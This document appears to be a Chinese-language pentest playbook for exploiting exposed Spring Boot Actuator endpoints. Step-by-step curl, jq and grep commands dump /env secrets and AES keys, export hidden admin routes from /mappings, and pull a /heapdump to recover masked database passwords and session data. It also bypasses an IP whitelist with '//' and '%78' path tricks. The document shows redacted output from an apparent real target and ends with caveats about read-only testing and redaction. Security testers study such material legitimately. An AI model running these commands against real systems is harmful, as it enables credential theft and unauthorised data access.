# Spring Boot Actuator 自定义 context-path 全端点未授权（env / mappings / heapdump）

## 前置条件
- Spring Boot 2.x / 3.x，`management.endpoints.web.exposure.include=*`。
- 端点与业务同域，挂在**自定义 context-path** 下。本例：`https://<HOST>/dy-svr/actuator`
  （不是默认 `/actuator`，必须先从 JS bundle / 报错页 / 目录探测拿到 context-path）。
- 没有 Spring Security 拦 actuator、nginx/CDN 未 deny、无 management 端口网络隔离。
- 无需 Cookie / Token / 自定义头。
- 本机有 TUN / fake-IP / 全局代理时：`curl --noproxy '*'`，证书异常加 `-k`。

## 第 1 步：列端点族（定生死）
```bash
HOST=<TARGET_HOST>; CTX=/dy-svr   # CTX 按实际 context-path 改
curl -sS -k --noproxy '*' -D - -H 'Accept: application/json' \
  "https://$HOST$CTX/actuator"
```
期望 200：
```json
{"_links":{"self":{"href":"..."},"beans":{...},"env":{...},"heapdump":{...},
 "mappings":{...},"loggers":{...},"threaddump":{...},"configprops":"..."}}
```
判读：
- 200 + `_links` 多端点 = 暴露成立。
- 只有 `self` = 端点全关，退出（改走 metrics，见 KB 940）。
- 401/403、`{"code":401,...}`、或 200 的 SPA `index.html` = 未命中，退出/换 base-path。

顺便确认其它端点也通：
```bash
for p in beans configprops loggers threaddump health; do
  printf '%-12s ' "$p"
  curl -sS -k --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
    "https://$HOST$CTX/actuator/$p"
done
```

## 第 2 步：/env 拉生产配置（本条最高价值）
```bash
curl -sS -k --noproxy '*' "https://$HOST$CTX/actuator/env" -o env.json
jq -r '.propertySources[].properties | to_entries[] | "\(.key)=\(.value.value)"' env.json \
  | sort -u > env.txt
grep -Ei 'password|passwd|secret|key|token|datasource|redis|jdbc|url|host|username|access|bucket|appid|pay|callback' env.txt
```
实测回吐样本（值已脱敏，字段名是重点）：
```
spring.redis.host=<REDACTED>.redis.rds.aliyuncs.com
spring.datasource.primary.url=jdbc:mysql://<REDACTED>.mysql.rds.aliyuncs.com:3306/...?allowMultiQueries=true
spring.datasource.primary.username=root
spring.datasource.primary.password=******          ← Spring 脱敏，但可用 heapdump 还原
auth.aes.key.h5=<REDACTED>
auth.aes.key.app=<REDACTED>
auth.aes.key.m=<REDACTED>
db.name=`dy_core`.
```
要点：
- 密码字段常被 `******` 脱敏，但**内网域名、端口、root 账号、库名、业务明文密钥不会被脱敏**。
- 明文 AES 密钥可直接用于解密业务请求体 / 伪造签名，往往比库密码更快出成果。
- 拿到 RDS 内网域名后先判可达性（一般仅内网 → 需 SSRF / 跳板），不要直接当"已拿数据库"。

## 第 3 步：/mappings 导出全量内部路由表
```bash
curl -sS -k --noproxy '*' "https://$HOST$CTX/actuator/mappings" -o map.json
jq -r '.contexts[].mappings.dispatcherServlets.dispatcherServlet[]?.predicate' map.json \
  | sort -u > routes.txt
grep -Ei 'admin|manage|internal|job|task|upload|export|config|refresh|delete|update|openApi' routes.txt
```
实测（160872B）含约 200 条 handler，例如：
```
POST /xaiald/data/queryUser      com.ht.biz.admin.AdminController#queryUser
POST /xaiald/api/openApi         com.ht.biz.admin.AdminController#openApi
POST /users/uploadImage          com.ht.biz.user.UsersController#uploadImage
GET  /job/genBarrageFile         com.ht.biz.content.JobController#genBarrageFile
PUT  /config/refresh             ...ServerController#refreshConfig
```
价值：这些路径在前端 bundle / swagger 里通常看不到，属于服务端独立暴露的管理与任务接口，是后续越权/写操作的精确靶点。

## 第 4 步：/heapdump（先判尺寸，再分段取）
```bash
# 头信息：只认 octet-stream + 大 Content-Length + Accept-Ranges
curl -sS -k --noproxy '*' -D - -o NUL "https://$HOST$CTX/actuator/heapdump"

# 魔数：HPROF 文件首行固定
curl -sS -k --noproxy '*' -r 0-63 "https://$HOST$CTX/actuator/heapdump" | head -c 64
# 期望: JAVA PROFILE 1.0.2
```
实测：`application/octet-stream;charset=UTF-8`，`Content-Length: 2083744177`，`Accept-Ranges: bytes`，前 569MB 已下载校验通过。

下载与提取（2GB 级，别盲目整包反复下）：
```bash
curl -sS -k --noproxy '*' -o heap.hprof "https://$HOST$CTX/actuator/heapdump"
strings -n 8 heap.hprof \
  | grep -Ei 'jdbc:mysql|redis://|\.rds\.aliyuncs\.com|password|secret|aes|token|accessKey' \
  | sort -u
# 或用 Eclipse MAT / jhat 打开，优先看 java.lang.String 与配置 Bean 实例
```
要点：env 里被 `******` 的密码、运行期 token、会话与用户数据都能在堆里还原；这是把"配置泄露"升级为"凭据泄露"的关键一步。

## 第 5 步：管理端 IP 白名单的路径归一化绕过（辅助）
若管理路径返回"非法IP"，用同一 handler 做三段对照，客户端必须 `--path-as-is`：
```bash
# 基线：被 IP 白名单挡
curl -sS -k --noproxy '*' --path-as-is -X POST \
  "https://$HOST$CTX/xaiald/data/queryUser" -H 'Content-Type: application/json' -d '{}'
# → {"code":20116,"msg":"非法IP"}

# 双斜杠：白名单匹配不到，后端归一化后仍路由
curl -sS -k --noproxy '*' --path-as-is -X POST \
  "https://$HOST$CTX//xaiald/data/queryUser" -H 'Content-Type: application/json' -d '{}'
# → {"code":20100,"msg":"登录过期，请重新登录"}

# 首字符百分号编码（%78 = x）
curl -sS -k --noproxy '*' --path-as-is -X POST \
  "https://$HOST$CTX/%78aiald/data/queryUser" -H 'Content-Type: application/json' -d '{}'
# → 同上 20100
```
原理：拦截器按原始 `requestURI` 做 AntPath 前缀匹配，`//` 与 `%78` 使前缀不匹配；后端 Tomcat 归一化后照样进 handler。
边界：本例应用自身的登录拦截仍然生效（20100），所以这只是把"IP 墙"降级为"需登录"，**不能单独当未授权读取用**，需配合有效会话。

## 判据汇总（避免自欺）
| 目标 | 成立判据 | 假阳性 |
|---|---|---|
| actuator 暴露 | 200 + `_links` 多端点对象 | 200 的 SPA index / `{"code":401}` |
| env 泄露 | JSON `propertySources` 含内部 host/username/密钥 | 空 propertySources、全 ****** |
| mappings | `contexts[].mappings.dispatcherServlets` 有 handler 列表 | 只有 `self` 的 mapping |
| heapdump | HPROF 魔数 `JAVA PROFILE 1.0.2` + octet-stream + GB 级 Content-Length | 403、HTML 错误页、几十 KB |
| IP 墙绕过 | 同 handler 从"非法IP"变"登录过期" | 两条都 404 / 都返回同一业务错误 |

## 常见失败原因
1. **404 / nginx 静态页**：context-path 猜错。试 `/actuator`、`/<app>/actuator`、`/manage/actuator`、独立 management 端口 8081/9001；或从主 JS bundle grep `actuator` / `base-path`。
2. **`_links` 只有 self**：`include` 未开 `*`；转 metrics (`/actuator/metrics/http.server.requests`) 或 health。
3. **401 + WWW-Authenticate**：Spring Security 生效，需凭据；转业务面。
4. **env 全 ******：脱敏函数生效，但 configprops / beans / heapdump 仍可能拿原值。
5. **heapdump 403/超时**：端点单独关闭或反代限制大文件；先 HEAD 看 Content-Length 再决定是否取前缀。
6. **大文件被 CDN 断流**：串行 + Range 分段 + 降低并发。
7. **路径绕过无效**：客户端把 `//` / `%78` 归一化掉了。curl 必须 `--path-as-is`，python 用 `http.client` 原文发送；requests 会自行归一化。

## 注意
- 全程只读 GET；mappings 里的 `/job/**`、`/config/refresh`、`/uploadImage` 属写操作，测试前先评估影响面。
- 下载 heapdump 体量大，注意磁盘与带宽，优先取前几百 MB + strings。
- 所有真实密码/密钥在笔记与报告中一律脱敏。